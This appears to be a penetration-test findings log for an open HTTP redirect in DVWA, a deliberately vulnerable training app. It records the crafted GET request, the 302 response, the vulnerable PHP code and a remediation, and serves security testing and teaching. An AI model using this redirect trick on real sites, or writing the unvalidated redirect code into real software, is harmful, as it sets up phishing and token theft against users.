# Findings Log — DVWA Open HTTP Redirect, Security: Low

## F-001 — Unvalidated redirect parameter sends users to arbitrary external sites
- Phase: exploitation
- Status: confirmed
- Severity: medium
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/open_redirect/source/low.php
- Timestamp: 2026-08-18T13:29:40Z
- Description: LOW copies the `redirect` parameter directly into the `Location` header. Supplying an external HTTPS URL redirected the browser off-site.
- Evidence:
  - Command: GET `/dvwa/vulnerabilities/open_redirect/source/low.php?redirect=https://example.com/lowredir20260818&proof=or-low-20260818`
  - Screenshot: ![Open redirect low landing](evidence/open-redirect-low-landing.png)

HTTP Request
```http
GET /dvwa/vulnerabilities/open_redirect/source/low.php?redirect=https://example.com/lowredir20260818&proof=or-low-20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
```

HTTP Response
```http
HTTP/1.1 302 Found
location: https://example.com/lowredir20260818
```
- Impact: Users can be bounced from a trusted DVWA URL to an attacker-controlled site for phishing or token theft setups.
- Remediation: Redirect only to exact server-side allowlisted destinations.
- Vulnerable code:
```php
if (array_key_exists ("redirect", $_GET) && $_GET['redirect'] != "") {
    header ("location: " . $_GET['redirect']);
    exit;
}
```
- Why it is vulnerable: attacker input is copied directly into the redirect target.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\open_redirect\source\low.php`
